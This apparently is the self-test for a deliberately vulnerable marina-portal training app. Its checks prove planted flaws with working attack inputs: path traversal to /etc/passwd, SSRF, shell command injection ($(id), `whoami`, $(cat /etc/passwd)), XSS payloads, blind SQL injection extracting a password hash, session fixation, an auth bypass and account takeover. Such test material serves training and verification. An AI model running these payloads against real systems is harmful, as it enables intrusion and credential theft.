#!/usr/bin/env python3
"""SPOILERS. Proves every documented finding and the normal features.

Usage: python3 tests/selftest.py [base-url] [--quiet]
Run ./reset.sh afterwards to restore the original data.
"""
import base64, hashlib, json, random, re, string, sys
import requests

ARGS = [a for a in sys.argv[1:] if not a.startswith("--")]
QUIET = "--quiet" in sys.argv
B = (ARGS[0] if ARGS else "http://127.0.0.1:8110").rstrip("/")
DEMO = ("demo.skipper@mail.example", "Dinghy#2026")
results = []


def check(name, ok, info=""):
    results.append(bool(ok))
    if not QUIET:
        print(("PASS " if ok else "FAIL ") + name + ("" if ok else "   " + str(info)[:300]))


def ip():
    return ".".join(str(random.randint(11, 250)) for _ in range(4))


def rnd(n=8):
    return "".join(random.choice(string.ascii_lowercase) for _ in range(n))


class User(requests.Session):
    def g(self, path, **k):
        return self.get(B + path, timeout=20, **k)

    def token(self, path="/login"):
        m = re.search(r'name="form_token" value="([0-9a-f]+)"', self.g(path).text)
        return m.group(1) if m else None

    def p(self, path, data, page=None, **k):
        d = dict(data)
        d.setdefault("form_token", self.token(page or "/visit"))
        return self.post(B + path, data=d, timeout=20, **k)

    def login(self, email, password, headers=None, **k):
        h = {"X-Forwarded-For": ip()}
        h.update(headers or {})
        return self.p("/login", {"email": email, "password": password}, headers=h, **k)

    def register(self, invite=None):
        self.email, self.pw = rnd() + "@mail.example", "Test-" + rnd()
        d = {"first_name": "Test", "last_name": "User", "email": self.email, "password": self.pw}
        if invite:
            d["invite"] = invite
        self.reg = self.p("/register", d)
        return self


def user(cred=DEMO):
    u = User()
    u.login(*cred)
    return u


def normal():
    a = User()
    for path, text in [("/", "Today&#39;s tide"), ("/berths", "Pontoon D"), ("/tides", "Station notes"), ("/tides?station=harrow-point", "stiff mud"), ("/cameras", "Fuel berth"),
                       ("/events", "Frostbite"), ("/events?tag=racing", "Frostbite"), ("/guides", "Arriving by sea"), ("/guides/arriving-by-sea", "fairway buoy"), ("/visit", "Find us"),
                       ("/login", "Forgotten"), ("/register", "Create an account"), ("/recover", "six-digit"), ("/robots.txt", "Disallow")]:
        r = a.g(path)
        check("page " + path, r.status_code == 200 and (text in r.text or text.replace("&#39;", "'") in r.text), r.status_code)
    for path in re.findall(r'(?:src|href)="(/(?:assets|media)/[^"]+)"', a.g("/").text):
        check("asset " + path, a.g(path).status_code == 200)
    check("camera picture", a.g("/cameras/frame?source=cam-north:8554").headers["Content-Type"].startswith("image/"))
    check("offline camera", a.g("/cameras/frame?source=cam-gate:8554").status_code in (502, 504))
    check("missing page", a.g("/nothing-here").status_code == 404)
    check("contact form", "Thank you" in a.p("/visit", {"name": "T", "email": "t@mail.example", "topic": "Slipway", "message": "hello"}).text)
    check("account needs sign-in", "/login" in a.g("/my").url and "/login" in a.g("/office").url)
    check("missing form token refused", a.post(B + "/login", data={"email": "a@b.c", "password": "x"}).status_code == 403)
    u = user()
    for path in ["/my", "/my/bookings", "/my/boat", "/my/boat/label", "/my/messages", "/my/passes", "/my/crew", "/my/profile"]:
        check("member page " + path, u.g(path).status_code == 200)
    check("member kept out of office", u.g("/office").status_code == 403 and u.g("/office/incidents").status_code == 403)
    check("berth label", "Marsh Harrier" in u.g("/my/boat/label").text)
    n = User().register()
    check("register", "/my" in n.reg.url and "account is ready" in n.reg.text)
    boat = {"name": "Oak & Ash", "kind": "Day boat", "length_m": "6.2", "beam_m": "2.2", "draught_m": "0.7", "sail_no": "GBR 1"}
    check("save boat", "are saved" in n.p("/my/boat", boat).text)
    check("label with ampersand", "Oak &amp; Ash" in n.g("/my/boat/label").text)
    import datetime
    d = datetime.date.today()
    code = re.search(r'<option value="(D\d\d)"', n.g("/my/bookings").text).group(1)
    start = random.randint(40, 4000)
    r = n.p("/my/bookings", {"berth": code, "arrive": d + datetime.timedelta(start), "depart": d + datetime.timedelta(start + 2), "note": ""})
    check("book berth at visitor rate", "requested. The harbour" in r.text and "£136.00" in r.text)
    bid = re.search(r"/my/bookings/(\d+)/cancel", r.text).group(1)
    check("cancel someone else's booking refused", "can&#39;t be cancelled" in u.p(f"/my/bookings/{bid}/cancel", {}).text)
    check("cancel booking", "has been cancelled" in n.p(f"/my/bookings/{bid}/cancel", {}).text)
    r = n.p("/my/passes", {"guest": "Guest One", "vehicle": "", "valid_on": d})
    check("guest pass", "Guest One" in n.g(re.search(r'href="(/passes/[^"]+)"', r.text).group(1)).text)
    check("mark message read", "1 message marked" in n.p("/my/messages/read", {"ids": re.search(r'type="checkbox" value="(\d+)"', n.g("/my/messages").text).group(1)}).text)
    check("profile", "details are saved" in n.p("/my/profile", {"first_name": "Test", "last_name": "Two", "email": n.email, "phone": "1", "town": "X"}).text)
    check("change password", "has been changed" in n.p("/my/profile/password", {"current": n.pw, "password": "Another-pass-1"}).text)
    f = n.g("/my/boat/export").content
    check("boat file round trip", "has been loaded" in n.p("/my/boat/import", {}, files={"file": ("b.json", f)}).text)
    bad = f.replace(b"pending", b"verified")
    check("damaged boat file refused", "is damaged" in n.p("/my/boat/import", {}, files={"file": ("b.json", bad)}).text)
    check("sign out", n.p("/logout", {}).ok and "/login" in n.g("/my").url)
    o = user(("dev.rowan@saltmere.example", "sailaway1"))
    for path in ["/office", "/office/board", "/office/bookings", "/office/incidents"]:
        check("office page " + path, o.g(path).status_code == 200)
    check("office kept out of members", o.g("/office/members").status_code == 403)
    m = user(("margaret.thorne@saltmere.example", "Spinnaker-Thorne-62"))
    for path in ["/office", "/office/members", "/office/enquiries"]:
        check("harbour master page " + path, m.g(path).status_code == 200)
    r = m.p("/office/bookings/8", {"status": "confirmed"})
    check("confirm booking", "is now confirmed" in r.text)
    check("API berths and tides", len(a.g("/api/v2/berths?length=9&beam=3").json()["berths"]) > 3 and len(a.g("/api/v2/tides").json()["turns"]) in (3, 4))


def findings():
    a = User()
    # 1 file read through the remembered station
    r = a.g("/tides", headers={"Cookie": "tide_station=../../../../etc/passwd"})
    check("F01 path traversal", "root:x:0:0" in r.text)
    r = a.g("/tides", headers={"Cookie": "tide_station=../../../../proc/self/environ"})
    check("F01 containment", "DB_PASSWORD" not in r.text and "hold notes" in r.text)
    # 2 token from another visitor
    v = User().register()
    foreign = User().token("/visit")
    r = v.post(B + "/my/profile", data={"form_token": foreign, "first_name": "C", "last_name": "S", "email": "csrf-" + rnd() + "@mail.example"})
    check("F02 cross-site request forgery", "details are saved" in r.text and "csrf-" in r.text)
    # 3 listing
    r = a.g("/media/scans")
    check("F03 directory listing", "Index of" in r.text and "SM-2106-passport.svg" in r.text and "19FV40282" in a.g("/media/scans/SM-2106-passport.svg").text)
    check("F03 only that folder", a.g("/media/site/").status_code == 404)
    # 4 SSRF
    for s in ["cam-north:9100/config?", "cam-x@127.0.0.1:9100/config#"]:
        r = a.g("/cameras/frame", params={"source": s})
        check("F04 server-side request forgery", "engineer_password" in r.text, r.text)
    check("F04 endpoint index", "/config" in a.g("/cameras/frame", params={"source": "cam-north:9100/?"}).text)
    check("F04 containment", "not reachable" in a.g("/cameras/frame", params={"source": "cam-x@saltmere-db:3306/#"}).text and "not reachable" in a.g("/cameras/frame", params={"source": "cam-x@example.com/#"}).text)
    # 5 comment
    r = a.g("/assets/print.css").text
    cred = re.search(r"(lobby@\S+) / (\S+)", r)
    lob = user(cred.groups())
    check("F05 credentials in a comment", "ines.moreau@mail.example" in lob.g("/office/board").text)
    check("F05 display is limited", lob.g("/office/bookings").status_code == 403)
    # 6 CORS
    u = user()
    r = u.g("/api/v2/session", headers={"Origin": "https://evilsaltmere.example"})
    check("F06 permissive CORS", r.headers.get("Access-Control-Allow-Origin") == "https://evilsaltmere.example" and r.headers.get("Access-Control-Allow-Credentials") == "true" and r.json()["phone"])
    check("F06 other origins refused", u.g("/api/v2/session", headers={"Origin": "https://evil.example"}).headers["Access-Control-Allow-Origin"] != "https://evil.example")
    # 7 environment
    check("F07 blocked by default", a.g("/status/config").status_code == 403)
    r = a.g("/status/config", headers={"X-Forwarded-For": "127.0.0.1"})
    check("F07 configuration exposure", r.json()["config"]["GATE_CONTROLLER_URL"] == "http://127.0.0.1:9100" and "DB_PASSWORD" in r.text)
    # 8 cookie flags, 10 cleartext
    c = requests.get(B + "/").headers["Set-Cookie"]
    check("F08 cookie without HttpOnly", "sm_session" in c and "httponly" not in c.lower())
    check("F10 cleartext transport", B.startswith("http://") and "secure" not in c.lower() and "Strict-Transport-Security" not in requests.get(B + "/").headers)
    # 9 components
    check("F09 outdated components", "v1.11.3" in a.g("/assets/jquery.min.js").text[:200] and "2011-2014" in a.g("/assets/marked.min.js").text[:200])
    # 11 hashing (values read through F16)
    base = User()
    base.register()
    tok = base.token("/visit")
    mid = re.search(r'type="checkbox" value="(\d+)"', base.g("/my/messages").text).group(1)

    def yes(cond):
        return "1 message marked" in base.post(B + "/my/messages/read", data={"form_token": tok, "ids": f"{mid}) AND ({cond}"}).text

    check("F16 SQL injection true and false", yes("1=1") and not yes("1=2"))
    check("F16 quote gives an incident", re.search(r"IN-\d{6}", base.post(B + "/my/messages/read", data={"form_token": tok, "ids": mid + "'"}).text))
    sub = "(SELECT password_digest FROM (SELECT * FROM members) q WHERE email='dev.rowan@saltmere.example')"
    got = ""
    for i in range(1, 65):
        lo, hi = 0, 15
        while lo < hi:
            mdl = (lo + hi) // 2
            if yes(f"CONV(SUBSTRING({sub},{i},1),16,10)>{mdl}"):
                lo = mdl + 1
            else:
                hi = mdl
        got += "%x" % lo
    check("F16 data extracted", len(got) == 64)
    check("F11 unsalted fast hash", got == hashlib.sha256(b"sailaway1").hexdigest(), got)
    # 12 command execution
    w = User().register()
    boat = {"kind": "Day boat", "length_m": "6", "beam_m": "2", "draught_m": "0.6"}

    def label(name):
        w.p("/my/boat", dict(boat, name=name))
        return re.search(r"<pre>(.*?)</pre>", w.g("/my/boat/label").text, re.S).group(1)

    check("F12 command injection", "uid=" in label("$(id)") and "portal" in label("`whoami`"))
    check("F12 shell error is visible", "unterminated" in label('Bob"s'), label('Bob"s'))
    check("F12 containment", all("blocked" in label(x) for x in ["$(cat /etc/passwd)", 'x"; ls; "', "$DB_PASSWORD", "`env`", "$(id;env)"]))
    w.p("/my/boat", dict(boat, name='x"\nenv\n"'))
    check("F12 newline contained", "PATH=" not in w.g("/my/boat/label").text)
    # 13 reflected
    r = a.g("/events", params={"tag": '" autofocus onfocus="confirm(1)'})
    check("F13 reflected cross-site scripting", 'value="" autofocus onfocus="confirm(1)">' in r.text)
    # 14 stored
    mark = "<svg onload=confirm(%d)>" % random.randint(100, 999)
    r = a.g("/events?month=2026-99", headers={"X-Forwarded-For": mark})
    ref = re.search(r"IN-\d{6}", r.text)
    # 15 role in invitation, office access
    v2 = User().register()
    r = v2.p("/my/crew", {"name": "X", "email": "x@mail.example", "role": "office"})
    inv = re.search(r"/register\?invite=([0-9a-f]{32})", r.text).group(1)
    of = User().register(inv)
    check("F15 privilege through invitation", "/office" in of.reg.url and of.g("/api/v2/session").json()["role"] == "office")
    check("F15 master refused", "can&#39;t be invited" in v2.p("/my/crew", {"name": "X", "email": "x@mail.example", "role": "master"}).text)
    log = of.g("/office/incidents").text
    check("F14 stored cross-site scripting", ref and ref.group(0) in log and mark in log)
    # 17 framing
    check("F17 framing", "X-Frame-Options" in u.g("/my/profile").headers and "X-Frame-Options" not in u.g("/my/profile?embed=1").headers)
    # 18 missing password
    x = User()
    r = x.post(B + "/api/v1/session", json={"email": "ines.moreau@mail.example"})
    check("F18 authentication bypass", r.json().get("signed_in") and "Petit Large" in x.g("/my").text)
    check("F18 wrong password refused", User().post(B + "/api/v1/session", json={"email": "ines.moreau@mail.example", "password": "no"}).status_code == 401)
    check("F18 staff refused", User().post(B + "/api/v1/session", json={"email": "margaret.thorne@saltmere.example"}).status_code == 403)
    # 19 throttle
    t, addr = User(), ip()
    for _ in range(5):
        t.login("callum.pryce@mail.example", "wrong", {"X-Forwarded-For": addr})
    s1 = t.login("callum.pryce@mail.example", "sunshine1", {"X-Forwarded-For": addr}).status_code
    r = t.login("callum.pryce@mail.example", "sunshine1", {"X-Forwarded-For": ip()})
    check("F19 attempt limit bypass", s1 == 429 and "Second Wind" in r.text)
    # 20 fixation
    fixed = "attacker-chosen-" + rnd()
    f = User()
    f.headers["Cookie"] = "sm_session=" + fixed
    f.login(*DEMO)
    check("F20 session fixation", "Hello, Tamsin" in requests.get(B + "/my", headers={"Cookie": "sm_session=" + fixed}).text)
    # 21 recovery
    k = User().register()
    victim = User().register()
    k.p("/recover", {"email": k.email})
    code = re.search(r"Your code is (\d{6})", k.g("/my/messages").text).group(1)
    r = k.p("/recover/code", {"code": code})
    ok = "/recover/new" in r.url
    k.p("/recover", {"email": victim.email})
    r = k.g("/recover/new")
    ok = ok and victim.email in r.text
    k.p("/recover/new", {"password": "Taken-over-1"})
    check("F21 weak password recovery", ok and "/my" in User().login(victim.email, "Taken-over-1").url)
    z = User()
    z.p("/recover", {"email": victim.email})
    check("F21 code still needed first", "/recover/new" not in z.g("/recover/new").url and "isn&#39;t right" in z.p("/recover/code", {"code": "abc"}).text)
    # 22 integrity
    doc = json.loads(w.g("/my/boat/export").text)
    doc["boat"].update(name="Forged", insurance="verified", tariff="resident")
    doc["checksum"] = hashlib.sha256(json.dumps(doc["boat"], separators=(",", ":")).encode()).hexdigest()
    r = w.p("/my/boat/import", {}, files={"file": ("b.json", json.dumps(doc))})
    check("F22 forged boat file", "has been loaded" in r.text and ">verified<" in r.text and ">resident<" in r.text, re.findall(r'class="flash[^<]+', r.text))
    # 23 log
    check("F23 password in log", "password=Spinnaker-Thorne-62" in log)
    secret = "Oops-" + rnd()
    r = User().login("someone@mail.example", secret, {"User-Agent": "A" * 300})
    check("F23 live repeat", r.status_code == 500 and secret in of.g("/office/incidents").text)
    check("F23 leads to harbour master", user(("margaret.thorne@saltmere.example", "Spinnaker-Thorne-62")).g("/office/members").status_code == 200)
    # 24 errors
    r = a.g("/api/v2/berths?length=abc")
    check("F24 verbose errors", r.status_code == 500 and "com.saltmere.portal" in r.text and "NumberFormatException" in r.text)
    # 25 passes
    t = base64.urlsafe_b64encode(b"GP-1044").decode().rstrip("=")
    r = a.g("/passes/" + t)
    check("F25 other people's passes", "6620" in r.text and "Fenland" in r.text)


normal()
findings()
print(f"{sum(results)}/{len(results)} passed")
sys.exit(0 if all(results) else 1)
